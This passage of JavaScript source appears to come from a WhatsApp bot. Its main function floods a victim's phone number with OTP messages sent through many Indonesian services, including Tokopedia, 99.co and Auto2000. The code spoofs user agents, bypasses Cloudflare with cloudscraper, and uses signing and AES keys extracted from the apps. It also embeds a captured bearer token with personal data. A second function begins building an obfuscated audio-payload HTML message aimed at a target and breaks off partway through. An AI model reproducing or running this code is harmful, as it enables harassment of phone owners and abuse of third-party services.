          'eyJhbGciOiJFUzI1NiIsInR5cCIgOiAiSldUIiwia2lkIiA6ICJybzJ6ZThOYkFNUW1QTlVVZFcwTjItNnE5bWNleHJHcHdFNS0xd3hQQWJzIn0.eyJleHAiOjE3ODEwOTA1MTQsImlhdCI6MTc4MTA4NjkxNCwianRpIjoiMWJmMjAxNDQtM2EyOS00MzJkLWIyYmItNGYxOTlmMTIzMGM4IiwiaXNzIjoiaHR0cHM6Ly9rZXljbG9hay1pZC45OS5jby9yZWFsbXMvOTlpZC1wcm9kIiwic3ViIjoiOTQ1MmE5MjgtNjkzZS00OWIxLWEzOTUtNGMwMThlNmQ3MTg0IiwidHlwIjoiQmVhcmVyIiwiYXpwIjoiZnJvbnRlbmQtYXBwIiwic2Vzc2lvbl9zdGF0ZSI6ImFlYTNhMDEzLTJmMDktNDU0Ni05M2Q5LWM1MmVkYWRiMGM0NSIsImFjciI6IjEiLCJyZWFsbV9hY2Nlc3MiOnsicm9sZXMiOlsic2VsbGVyIiwidW1hX2F1dGhvcml6YXRpb24iLCJkZWZhdWx0LXJvbGVzLTk5aWQtcHJvZCIsImJ1eWVyIl19LCJzY29wZSI6InByb2ZpbGUtbWluaW1pemUgY29yZS11dWlkIGVtYWlsIiwic2lkIjoiYWVhM2EwMTMtMmYwOS00NTQ2LTkzZDktYzUyZWRhZGIwYzQ1IiwiY29yZV91dWlkIjoiMmI4OTg0MzQtMjE3MC00MGRmLTgwNmYtN2I4ZWNjOGUwZjQ4IiwiZW1haWxfdmVyaWZpZWQiOmZhbHNlLCJjb3JlX2NvbnN1bWVyX3V1aWQiOiIxOGU5ODcyMy0wOWY5LTRlMzEtYjQzYS1jOGVlMjAwZWVmNWIiLCJwcmVmZXJyZWRfdXNlcm5hbWUiOiJoc2hoc2pzajEyMiIsImNvcmVfY3VzdG9tZXJfdXVpZCI6ImQ5MTI3NDBkLWNhYzYtNDYyYS04YmE1LTMzYWE1MDc2MDdjMiIsImVtYWlsIjoidHN0dHR0dHRndHR0QGdtYWlsLmNvbSJ9.CcZpFr2eggmtVoWpUPuWTYg2LQ-qxH0GV4yx9q1_ZnB4pt13JIbTclvEytnqdLl9w9d8BKzCeGIiEnf0oQZpbw';

        const ua =
          'Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36';

        const request = (urlStr, method, headers, body) =>
          new Promise((resolve, reject) => {
            const u = new URL(urlStr);
            const req = https.request(
              {
                hostname: u.hostname,
                path: u.pathname + u.search,
                method: method,
                headers: headers,
                timeout: 15000,
              },
              (res) => {
                let data = '';
                let cookies = res.headers['set-cookie'];
                res.on('data', (chunk) => (data += chunk));
                res.on('end', () => resolve({ status: res.statusCode, data, cookies }));
              }
            );
            req.on('error', reject);
            req.on('timeout', () => req.destroy(new Error('Timeout')));
            if (body) req.write(body);
            req.end();
          });

        let token = staticToken;

        try {
          const getRes = await request('https://www.99.co/id?utm_source=chatgpt.com', 'GET', {
            'User-Agent': ua,
            'Accept-Language': 'id,en-US;q=0.9',
            Origin: 'https://www.99.co',
            Referer: 'https://www.99.co/id?utm_source=chatgpt.com',
          });

          if (getRes.cookies) {
            const acsCookie = getRes.cookies.find((c) => c.startsWith('_99-acs-token='));
            if (acsCookie) {
              token = acsCookie.split(';')[0].split('=')[1];
            }
          }
        } catch {}

        const payload = JSON.stringify({
          brand: '99id',
          destination_address: phonePlus,
          type_id: 2,
        });

        const postRes = await request(
          'https://www.99.co/id/api/biz/messaging/otp-events',
          'POST',
          {
            Host: 'www.99.co',
            Authorization: `Bearer ${token}`,
            'Content-Type': 'application/json',
            Accept: 'application/json, text/plain, */*',
            Origin: 'https://www.99.co',
            Referer: 'https://www.99.co/id?utm_source=chatgpt.com',
            'User-Agent': ua,
            'sec-ch-ua': '"Chromium";v="148", "Google Chrome";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-platform': '"Android"',
            'sec-ch-ua-mobile': '?1',
            'Content-Length': Buffer.byteLength(payload),
          },
          payload
        );

        const ok = postRes.status >= 200 && postRes.status < 300;
        return { ok, data: postRes.data };
      },
    ],

    [
      'astra',
      async () => {
        const cloudscraper = (await import('cloudscraper')).default;

        const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone62 = rawPhone.startsWith('62')
          ? rawPhone
          : '62' + (rawPhone.startsWith('0') ? rawPhone.slice(1) : rawPhone);

        const getRes = await cloudscraper.get('https://www.astra-daihatsu.id/register');

        let csrf = null;
        let m = getRes.match(/<meta\s+name="csrf-token"\s+content="([^"]+)"/);
        if (m) csrf = m[1];
        if (!csrf) {
          m = getRes.match(/[a-f0-9]{8}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{4}-[a-f0-9]{12}/);
          if (m) csrf = m[0];
        }
        if (!csrf) csrf = 'c5de9b78-1136-4a89-9cbd-e9aba82dfaef';

        const postRes = await cloudscraper.post(
          'https://www.astra-daihatsu.id/otp/whatsapp/generate',
          {
            json: { phoneNo: phone62 },
            headers: {
              'Content-Type': 'application/json; charset=UTF-8',
              csrftoken: csrf,
              Origin: 'https://www.astra-daihatsu.id',
              Referer: 'https://www.astra-daihatsu.id/register',
            },
          }
        );

        const ok = Boolean(postRes && postRes.success !== false);
        return { ok, data: postRes };
      },
    ],

    [
      'auto2000',
      async () => {
        const cloudscraper = (await import('cloudscraper')).default;

        const rawPhone = String(target).split('@')[0].split(':')[0].replace(/\D/g, '');
        const phone08 = rawPhone.startsWith('0')
          ? rawPhone
          : '0' + (rawPhone.startsWith('62') ? rawPhone.slice(2) : rawPhone);

        const headers = {
          Accept: 'application/json',
          'Content-Type': 'application/json',
          Origin: 'https://auto2000.co.id',
          Referer: 'https://auto2000.co.id/verifikasi-otp?source=login',
        };

        const checkAcc = await cloudscraper.post(
          'https://auto2000.co.id/api/customer/v1/saphybris/customers/check-account',
          {
            json: { phoneNumber: phone08, needVerification: true },
            headers,
          }
        );

        const isRegistered = checkAcc?.phoneRegisteredAndVerified === true;
        const otpMode = isRegistered ? true : false;

        const otpRes = await cloudscraper.post(
          'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
          {
            json: {
              phoneNumber: phone08,
              isCheckOtpLimit: true,
              uniqueID: phone08,
              isLogin: otpMode,
              dacUnicode: '',
            },
            headers,
          }
        );

        let fallbackRes = null;
        if (!isRegistered) {
          fallbackRes = await cloudscraper.post(
            'https://auto2000.co.id/api/customer/v1/saphybris/whatsapp/generate-otp',
            {
              json: {
                phoneNumber: phone08,
                isCheckOtpLimit: true,
                uniqueID: phone08,
                isLogin: true,
                dacUnicode: '',
              },
              headers,
            }
          );
        }

        const ok = Boolean(
          (otpRes && otpRes.success !== false && !otpRes.errors) ||
            (fallbackRes && fallbackRes.success !== false && !fallbackRes.errors)
        );
        return { ok, data: { checkAcc, otpRes, fallbackRes } };
      },
    ],

    [
      'kredione',
      async () => {
        const raw = String(target ?? '').trim();
        const digits = raw.split('@')[0].split(':')[0].replace(/\D/g, '');
        const mobile = digits.startsWith('62')
          ? `0${digits.slice(2)}`
          : digits.startsWith('0')
            ? digits
            : digits.startsWith('8')
              ? `0${digits}`
              : digits;

        const BASE = 'https://m.kredione.id';
        const API_BASE = `${BASE}/gateway`;
        const LANDING_URL = `${BASE}/#/registerV2?campaign_name=GG_h5_Search_kredione_Industry_fire_creditall_auto_20260331`;
        const USER_AGENT =
          'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';

        const MERCHANT_NO = '6666XF20230306001';
        const MSG_ID = '666';
        const APP_ID = '10000000006666001';
        const GW_PUBLIC_KEY =
          'YyQyCaWdilrUL3oFZ6oeS8ZvWxHuGkmFsTZvq3eKYLyMY3autqJK2ik7EzuMpaCRBJ5ojwB3Ffs9vSqhT67Kx' +
          'G3KbAiQgf12qNZDGYfVaAEtscbJXCcGvSDIWsbuZkmyH5NzlcsZsOR90HvGPZCD9OFcIYbksqfoDcLISB8kFaONi7' +
          'TwYpofSuJLYGaJvDROyeG74kvJCriGBICGZE3MDVWej7pXaUtSnofre6GFJhUD673thInTvDLFiw7yS1GF';
        const AES_KEY = '5KF4efouyBWmx643Hps1uw==';
        const CHANNEL = 'com.id.kredi360';
        const APP_MERCHANT = 'ZF_360_CREDIT';
        const SEND_ENDPOINT = '/idn-app-server/api/v2/verification/send_code/';

        const cookieJar = new Map();
        const storeCookies = (res) => {
          const list = res.headers.getSetCookie?.() || [];
          for (const item of list) {
            const pair = item.split(';')[0];
            const idx = pair.indexOf('=');
            if (idx > 0) cookieJar.set(pair.slice(0, idx).trim(), pair.slice(idx + 1).trim());
          }
        };
        const getCookieHeader = () =>
          Array.from(cookieJar.entries())
            .map(([k, v]) => `${k}=${v}`)
            .join('; ');

        const initRes = await fetch(LANDING_URL, {
          method: 'GET',
          headers: {
            Accept: 'application/json, text/plain, */*',
            Origin: BASE,
            Referer: `${BASE}/`,
            'User-Agent': USER_AGENT,
          },
        });
        storeCookies(initRes);

        const signedHeaders = (path, method) => {
          const timestamp = Date.now();
          const fields = {
            api_gw_public_key: GW_PUBLIC_KEY,
            app_id: APP_ID,
            merchant_no: MERCHANT_NO,
            method_name: path,
            msg_id: MSG_ID,
            request_method: method,
            sign_timestamp: timestamp,
          };
          let rawSign = '';
          for (const key of Object.keys(fields).sort()) {
            if (key === 'sign_timestamp') {
              rawSign += 'timestamp' + String(fields[key]);
            } else {
              rawSign += key + String(fields[key]);
            }
          }
          const text = `secret${AES_KEY}${rawSign}${AES_KEY}secret`.toUpperCase();
          const signature = crypto.createHash('md5').update(text, 'utf8').digest('hex');

          const cookieStr = getCookieHeader();
          return {
            Accept: 'application/json, text/plain, */*',
            Origin: BASE,
            Referer: `${BASE}/`,
            'User-Agent': USER_AGENT,
            channel: CHANNEL,
            appMerchant: APP_MERCHANT,
            appId: '12',
            'Content-Type': 'application/json;charset=UTF-8',
            merchant_no: MERCHANT_NO,
            msg_id: MSG_ID,
            app_id: APP_ID,
            method_name: path,
            request_method: method,
            sign_timestamp: String(timestamp),
            api_gw_public_key: GW_PUBLIC_KEY,
            request_sign: signature,
            ...(cookieStr ? { Cookie: cookieStr } : {}),
          };
        };

        const query = new URLSearchParams({
          method: 'whatsapp',
          reason: 'register',
          phone_number: mobile,
        }).toString();
        const path = `${SEND_ENDPOINT}?${query}`;

        const res = await fetch(API_BASE + path, {
          method: 'POST',
          headers: signedHeaders(path, 'post'),
        });
        const body = await res.json();
        const ok = body?.suc === true || body?.status === 0;
        return { ok, data: body };
      },
    ],

    [
      'rupiahcepat',
      async () => {
        const raw = String(target ?? '').trim();
        const digits = raw.split('@')[0].split(':')[0].replace(/\D/g, '');
        const mobile = digits.startsWith('62')
          ? `0${digits.slice(2)}`
          : digits.startsWith('0')
            ? digits
            : digits.startsWith('8')
              ? `0${digits}`
              : digits;

        const BASE = 'https://apiservice.rupiahcepatweb.com';
        const USER_AGENT =
          'Mozilla/5.0 (Linux; Android 13; SM-G991B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';
        const AES_KEY = Buffer.from('889511be9163d0d23997851e61033282', 'hex');
        const AES_IV = Buffer.from('ec1d0eafaa9bbc096dfe255c86db9905', 'hex');
        const SALT = '&97dab6b088ad';
        const OTP_CHANNEL = '2';

        const headers = {
          Accept: 'application/json, text/plain, */*',
          'Content-Type': 'application/x-www-form-urlencoded',
          Origin: 'https://h5.rupiahcepat.co.id',
          Referer: 'https://h5.rupiahcepat.co.id/',
          'User-Agent': USER_AGENT,
          'x-app-version-code': '999',
          'x-platform': 'h5-whatsapp',
        };

        const uuid = `${Date.now()}${crypto.randomBytes(6).toString('hex')}`;
        const baseParams = () => {
          const now = String(Date.now());
          return {
            access_token: '',
            city: '',
            app_free_memory: '',
            longitude: '0',
            total_boot_time_wake: '',
            ui_version: '',
            noise: '',
            battery_max: '',
            app_avaliable_memory: '',
            app_version: '9.9.9',
            app_version_code: '999',
            version_code: '999',
            platform: 'h5',
            app_max_memory: '',
            brand: '',
            manufacturer: '',
            mem: '',
            tz: '',
            total_boot_time: '',
            lat: '0',
            latitude: '0',
            is_sim: '0',
            is_simulator: '0',
            lon: '0',
            is_tt: '0',
            time_zone: '',
            cpu_num: '',
            product: '',
            device: '',
            is_google_service: '0',
            battery_level: '0.7',
            uuid,
            request_time: now,
            uptime: now,
            rcid: uuid,
            net: 'other',
            model: '',
            width: '412',
            network: 'other',
            height: '915',
            os: 'other',
          };
        };

        const encrypt = (data) => {
          const merged = baseParams();
          for (const [k, v] of Object.entries(data)) {
            merged[k] = v === null || v === undefined ? '' : v;
          }
          const signedKeys = Object.keys(merged).sort().slice(0, 20);
          const rawStr = signedKeys.map((k) => `${k}=${merged[k]}`).join('&');
          merged.signature = crypto
            .createHash('md5')
            .update(rawStr + SALT, 'utf8')
            .digest('hex');

          const cipher = crypto.createCipheriv('aes-128-cbc', AES_KEY, AES_IV);
          const body = Buffer.from(JSON.stringify(merged), 'utf8');
          const blob = Buffer.concat([cipher.update(body), cipher.final()]).toString('base64');
          return encodeURIComponent(blob);
        };

        const decrypt = (blob) => {
          const decoded = decodeURIComponent(blob);
          const decipher = crypto.createDecipheriv('aes-128-cbc', AES_KEY, AES_IV);
          const rawBuf = Buffer.concat([
            decipher.update(Buffer.from(decoded, 'base64')),
            decipher.final(),
          ]);
          return JSON.parse(rawBuf.toString('utf8'));
        };

        const res = await fetch(`${BASE}/api/v2/request_auth_code`, {
          method: 'POST',
          headers,
          body: `data=${encrypt({ mobile, sms_type: '8', otp_channel: OTP_CHANNEL })}`,
        });
        const body = await res.json();
        if (body?.code === 0 && body?.data) {
          body.real = decrypt(body.data);
        }
        const ok = body?.code === 0;
        return { ok, data: body };
      },
    ],

    [
      'duniaGamesOtp',
      async () => {
        const USER_AGENTS = [
          'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.0.0 Mobile Safari/537.36',
          'Mozilla/5.0 (Linux; Android 13; SM-S918B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Mobile Safari/537.36',
          'Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1',
          'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36',
          'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36',
        ];
        const ua = () => USER_AGENTS[Math.floor(Math.random() * USER_AGENTS.length)];

        const raw = String(target ?? '').trim();
        const n = raw.split('@')[0].split(':')[0].replace(/[\s+-]/g, '').replace(/\D/g, '');
        const p62 = n.startsWith('08') ? '62' + n.slice(1) : n.startsWith('8') ? '62' + n : n;
        const fmtplus = (p) => (p.startsWith('+') ? p : '+' + p);
        const fmtphone = (p) =>
          p.startsWith('62')
            ? p.slice(2)
            : p.startsWith('+62')
              ? p.slice(3)
              : p.startsWith('0')
                ? p.slice(1)
                : p;

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 15000);
        try {
          const res = await fetch('https://api.duniagames.co.id/api/user/api/v2/user/send-otp', {
            method: 'POST',
            headers: {
              'User-Agent': ua(),
              Accept: 'application/json, text/plain, */*',
              'Content-Type': 'application/json',
              Origin: 'https://duniagames.co.id',
              'x-device': '85d3da46-4d56-4675-90fc-e27926c56de1',
            },
            body: JSON.stringify({
              phoneNumber: fmtplus(p62),
              userName: fmtphone(p62),
            }),
            signal: controller.signal,
          });
          const text = await res.text();
          const low = text.toLowerCase();
          const limited = [
            'rate limit',
            'too many',
            'limit',
            'exceeded',
            'banned',
            'blocked',
            'tunggu 1x24',
          ].some((k) => low.includes(k));
          const ok = !limited && (res.status === 200 || res.status === 201 || res.status === 202);
          return { ok, data: text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'adiraku',
      async () => {
        const cleaned = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[\s-]/g, '');
        let digits = (cleaned.startsWith('+') ? cleaned.slice(1) : cleaned).replace(/\D/g, '');
        if (digits.startsWith('08')) digits = '62' + digits.slice(1);
        else if (digits.startsWith('8')) digits = '62' + digits;
        const local08 = '0' + digits.slice(2);

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 12000);
        try {
          const res = await fetch('https://prod.adiraku.co.id/ms-auth/auth/generate-otp-vdata', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json; charset=utf-8',
              'User-Agent':
                'Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36',
              Origin: 'https://adiraku.co.id',
              Referer: 'https://adiraku.co.id/',
            },
            body: JSON.stringify({
              mobileNumber: local08,
              type: 'prospect-create',
              channel: 'whatsapp',
            }),
            signal: controller.signal,
          });
          const text = await res.text();
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          const ok =
            res.status >= 200 &&
            res.status < 300 &&
            (json?.success === true || String(json?.message ?? '').toLowerCase() === 'success');
          return { ok, data: json ?? text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'tokopedia',
      async () => {
        const cleaned = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[\s-]/g, '');
        let digits = (cleaned.startsWith('+') ? cleaned.slice(1) : cleaned).replace(/\D/g, '');
        if (digits.startsWith('08')) digits = '62' + digits.slice(1);
        else if (digits.startsWith('8')) digits = '62' + digits;

        const ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36';
        const pageUrl = `https://accounts.tokopedia.com/otp/c/page?otp_type=116&msisdn=${encodeURIComponent(digits)}&ld=${encodeURIComponent('https://accounts.tokopedia.com/register')}`;
        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 12000);

        try {
          const getRes = await fetch(pageUrl, {
            method: 'GET',
            headers: { 'User-Agent': ua },
            signal: controller.signal,
          });
          const html = await getRes.text();
          const tokenMatch = html.match(/<input\s+id="Token"\s+value="([^"]+)"/i);
          if (!tokenMatch?.[1]) {
            return { ok: false, data: 'Token tidak ditemukan' };
          }

          const setCookies =
            typeof getRes.headers.getSetCookie === 'function'
              ? getRes.headers.getSetCookie()
              : getRes.headers.get('set-cookie')
                ? [getRes.headers.get('set-cookie')]
                : [];

          const cookieHeader = setCookies
            .map((item) => item.split(';')[0].trim())
            .filter(Boolean)
            .join('; ');

          const body = new URLSearchParams({
            otp_type: '116',
            msisdn: digits,
            tk: tokenMatch[1],
            email: '',
            original_param: '',
            user_id: '',
            signature: '',
            number_otp_digit: '6',
          }).toString();

          const postRes = await fetch('https://accounts.tokopedia.com/otp/c/ajax/request-wa', {
            method: 'POST',
            headers: {
              'User-Agent': ua,
              'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
              'X-Requested-With': 'XMLHttpRequest',
              ...(cookieHeader ? { Cookie: cookieHeader } : {}),
            },
            body,
            signal: controller.signal,
          });

          const text = await postRes.text();
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          const ok =
            postRes.status >= 200 &&
            postRes.status < 300 &&
            json?.success !== false &&
            !json?.err_code;
          return { ok, data: json ?? text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'otpSinga',
      async () => {
        let digits = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        if (digits.startsWith('62')) digits = digits.slice(2);
        if (digits.startsWith('0')) digits = digits.slice(1);
        const phoneNoPlus = '62' + digits;

        const DEVICES = [
          {
            model: 'SM-S928B',
            ua: 'Mozilla/5.0 (Linux; Android 14; SM-S928B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
          },
          {
            model: 'Pixel 8 Pro',
            ua: 'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
          },
          {
            model: 'Xiaomi 14 Ultra',
            ua: 'Mozilla/5.0 (Linux; Android 14; Xiaomi 14 Ultra) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/147.0.0.0 Mobile Safari/537.36',
          },
        ];

        const device = DEVICES[Math.floor(Math.random() * DEVICES.length)];
        const url =
          'https://api102.singa.id/new/login/sendWaOtp?versionName=2.4.7&versionCode=153&model=' +
          encodeURIComponent(device.model) +
          '&systemVersion=16&platform=android&appsflyer_id=';

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 8000);
        try {
          const res = await fetch(url, {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json; charset=utf-8',
              'User-Agent': device.ua,
            },
            body: JSON.stringify({
              mobile_phone: phoneNoPlus,
              type: 'mobile',
              is_switchable: 1,
            }),
            signal: controller.signal,
          });

          const text = await res.text();
          let data = {};
          try {
            data = JSON.parse(text);
          } catch {}

          const ok = String(data?.msg) === 'Success';
          return { ok, data: data && Object.keys(data).length ? data : text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'indosakuOtp',
      async () => {
        let digits = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        if (digits.startsWith('62')) digits = '0' + digits.slice(2);
        else if (digits.startsWith('8')) digits = '0' + digits;
        const mobile = digits;

        const BASE = 'https://app.indosaku.id';
        const SEND_PATH = '/jdn49uXCY9hp/mvNa/f8t_UdUf';
        const AES_KEY = Buffer.from('b0b53117-94ab-424f-91c4-10a78f42', 'utf8');
        const APP_VERSION = '112';
        const OTP_CHANNEL = '1';

        const encryptPayload = (payloadObj) => {
          const rawStr = JSON.stringify(payloadObj);
          const cipher = crypto.createCipheriv('aes-256-ecb', AES_KEY, null);
          const encrypted = Buffer.concat([cipher.update(rawStr, 'utf8'), cipher.final()]);
          return encrypted.toString('base64');
        };

        const decryptResponse = (rawText) => {
          const blob = String(rawText ?? '').trim();
          if (blob.startsWith('{')) return JSON.parse(blob);
          const cleaned = blob.replace(/"/g, '');
          const decipher = crypto.createDecipheriv('aes-256-ecb', AES_KEY, null);
          const decryptedBuf = Buffer.concat([
            decipher.update(Buffer.from(cleaned, 'base64')),
            decipher.final(),
          ]);
          return JSON.parse(decryptedBuf.toString('utf8'));
        };

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 30000);
        try {
          const res = await fetch(BASE + SEND_PATH, {
            method: 'POST',
            headers: {
              bZ6LZqlrL6vMGIwhALp: 'IND',
              rGjS96: APP_VERSION,
              lAsnNVkU0U9C: 'android',
              g9Z76E9boK: 'Google',
              x6FDnYreNpNWph: '',
              b9uMD: crypto.randomBytes(8).toString('hex'),
              'Content-Type': 'application/json; charset=UTF-8',
              'User-Agent': 'okhttp/4.12.0',
            },
            body: encryptPayload({
              cVWzn1Oq: Number(OTP_CHANNEL),
              e8dv2iH: 'INSA4',
              yidTRs: mobile.slice(1),
              mKm0HT8WuK: OTP_CHANNEL,
              fnKDg: 'Google',
            }),
            signal: controller.signal,
          });

          const rawText = await res.text();
          const body = decryptResponse(rawText);
          const dataObj = body?.data && typeof body.data === 'object' ? body.data : {};
          const ok = body?.code === 200 && dataObj.tsFzo === 1;
          return { ok, data: body };
        } finally {
          clearTimeout(timer);
        }
      },
    ],

    [
      'uangmeOtp',
      async () => {
        let digits = String(target ?? '').trim().split('@')[0].split(':')[0].replace(/[^0-9]/g, '');
        if (digits.startsWith('62')) digits = digits.slice(2);
        else if (digits.startsWith('0')) digits = digits.slice(1);
        const num62 = '62' + digits;

        const aid = 'gaid_15497a9b-2669-42cf-ad10-' + crypto.randomBytes(6).toString('hex');
        const url =
          'https://api.uangme.com/api/v2/sms_code?phone=' +
          encodeURIComponent(num62) +
          '&scene_type=login&send_type=wp';

        const controller = new AbortController();
        const timer = setTimeout(() => controller.abort(), 15000);
        try {
          const res = await fetch(url, {
            method: 'GET',
            headers: {
              aid,
              android_id: 'b787045b140c631f',
              app_version: '300504',
              brand: 'samsung',
              carrier: '00',
              'Content-Type': 'application/x-www-form-urlencoded',
              country: '510',
              dfp: '6F95F26E1EEBEC8A1FE4BE741D826AB0',
              fcm_reg_id:
                'frHvK61jS-ekpp6SIG46da:APA91bEzq2XwRVb6Nth9hEsgpH8JGDxynt5LyYEoDthLGHL-kC4_fQYEx0wZqkFxKvHFA1gfRVSZpIDGBDP763E8AhgRjDV7kKjnL-Mi4zH2QDJlsrzuMRo',
              gaid: 'gaid_15497a9b-2669-42cf-ad10-d0d0d8f50ad0',
              lan: 'in_ID',
              model: 'SM-G965N',
              ns: 'wifi',
              os: '1',
              timestamp: String(Math.floor(Date.now() / 1000)),
              tz: 'Asia%2FBangkok',
              'User-Agent': 'okhttp/3.12.1',
              v: '1',
              version: '28',
            },
            signal: controller.signal,
          });

          const text = await res.text();
          let json = null;
          try {
            json = JSON.parse(text);
          } catch {}
          const ok = String(json?.code ?? null) === '200' || text.includes('"code":"200"');
          return { ok, data: json ?? text };
        } finally {
          clearTimeout(timer);
        }
      },
    ],
  ];

  const settled = await Promise.allSettled(
    providers.map(async ([name, fn]) => {
      const res = await fn();
      return { name, ok: Boolean(res?.ok), data: res?.data ?? null };
    })
  );

  const sukses = [];
  const error = [];

  settled.forEach((item, idx) => {
    const name = providers[idx][0];
    if (item.status === 'fulfilled' && item.value.ok) {
      sukses.push(name);
    } else {
      error.push(name);
    }
  });

  console.log(`SUKSES (${sukses.length}): ${sukses.join(', ') || '-'} | ERROR (${error.length}): ${error.join(', ') || '-'}`);

  return { sukses, error };
}

async function elynnvi(sock, target) {
  const uid = () => 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
    const r = Math.random() * 16 | 0
    return (c === 'x' ? r : (r & 3 | 8)).toString(16)
  })

  const fill = (s, n) => Buffer.concat([
    Buffer.from(s),
    Buffer.from(Array.from(
      { length: n - Buffer.byteLength(s) },
      () => Math.random() * 256 | 0
    ))
  ]).toString('base64')

  const id = uid()
  const mid = uid().replaceAll('-', '').toUpperCase()

  const html = `<!doctype html>
<html>
<head>
<meta name="viewport" content="width=device-width,initial-scale=1">
</head>
<body>
<script>
(async function() {
  try {
    const AC = window.AudioContext || window.webkitAudioContext;
    if (!AC) return;

    const ctx = new AC();
    await ctx.resume();
    
    const base64Data = "SUQzBAAAAAAAI1RTU0UAAAAPAAADTGF2ZjU5LjI3LjEwMAAAAAAAAAAAAAAA//uQZAAE8AAAaQAAAAgAAA0gAAABDO1aysSkacAAADSAAAAEIAV2ggAdEgQR3J3PVHN0msfFBd8ICMVAwJBWMGSdZhfUeqOR1dMJEvxXesTpYQRXsEPCTrghDnSfQn8kpkaAzEE8EOZP/9OfXTfQGOBwumhUn/ppwQHYnZP//RQAOaE+HMDM5qJhE0pYQHkOMTOM0hgd20h3aU3khfQzCabLVBjMIh4gCATXENQcTmImFw4ySFWp1EDQDEJgUtCC8kTnFQIKNwLHQCLMiFCwhMy2BDxrDxnQ61m0aw/EsoQuDQjm6BHglBiwO+2NVYOASrIv49gZhwtoSNyo/bCwE7LnSEbI1FuEBIChOOQbiUkmHwWZvLD09EpTS4Rhvnng5Nen+05F/y8fwB8DgipM9jLR6kRhMy9uThgb6Xx8Z0h9i6HgvnnRfTdf/T/+GPsG4SSmW4NQ4izgS67Nx1r/GvhdsyIEwiiPMggPwABBp5rVZ25zcVrM3Qod9nCs7LkupMpBKMOeiik3aiYWcxgBNBSkFC65aFZ7tjx2qttSPShe//uSZIqG9tVdM4Mae3AAAA0gAAABGel04Mzh68gAADSAAAAEkYSAaZPIEFCTQAaLDl3LLOStXrvxIx3lPCD8JgeMZFjtci6FGuTij4pQfcAmb/DaN8yIJjj3kYxhx4bcJikyXNBdC7qt/AHO9LNnUxDYlPPrYbCov8lQ5PDeDgcWAk/E7G+9KNRha1HIMsx8ZxK+IfZJKscklbGLEv/n/5kM0Vgacb0PKDkO1rGhAr/7+6kB+Hoasy0B18oB1VcChmSiaIK2GmoS2BGaycK6VzDS26/woIZBgYgl4mWZ4m9JlKBlp3J0phoOPC9TcTOcyhVuAAEzFhB0ptebTjoAdgEpC4jUJPMGONwGWOIvNj6JjqMrgdpEAsvXO0NckIlc8uyCaPcQa45Dj0FmNyizMSyowNCWtfC3GL1d/34xlbhtPlGNfvcN63/9zsbypOa5+rkYpIxObvxCKS+5zcrt7zzvU+WHP3b3Yzyr2929VO0lipSc1KLErp8868Ny+V287mGsKTGn7nrevw3T09jdPb1////+sPqUljBEFQCVBABQBv/7kmR0gAcIaEI1ZwAAAAANIKAAARwdmTX5nAAAAAA0gwAAACCEVi05qwSufaghIGDguOFZkUnFRwVGegweQHjAoZ/FUmTBUhzpev+GwNhZDuLnaFD5dNtzIgAQGluOzpYZkK93lpWbIiAwgKQqqze/fr+nJS37cYL/oTVLn+oYTNSz+U9EsSP2r0bdmjmXXyfjCkje+yqzE3Zf6HJfdqyq/GocsXc8887tJuzPXcN4TFjlXLOpS48tVpZTVaTWNNvLlv/ykGOq9JjYr272rFPhXzxz/us+f/ccsu/jrWH/lXpqSn3fvY7l8vzszeccoYfn8Kl61Tc+mq2f/9DNpNFUhIsGN63W63W/Uy4zAt1Ix0GmkCkOoVOYEMAJTDAowwiBzeDhgIOxkEEqIwEMOMcfZS+MvnQOiDQazmbqotPjSMjE2xqtWATompPE7z97nbbWG6SqlYZD8fgGijbTrDPpfGHsT7uPfNOnXjEYk+49BcZeJ+KOGWzOq6zmw72vI7V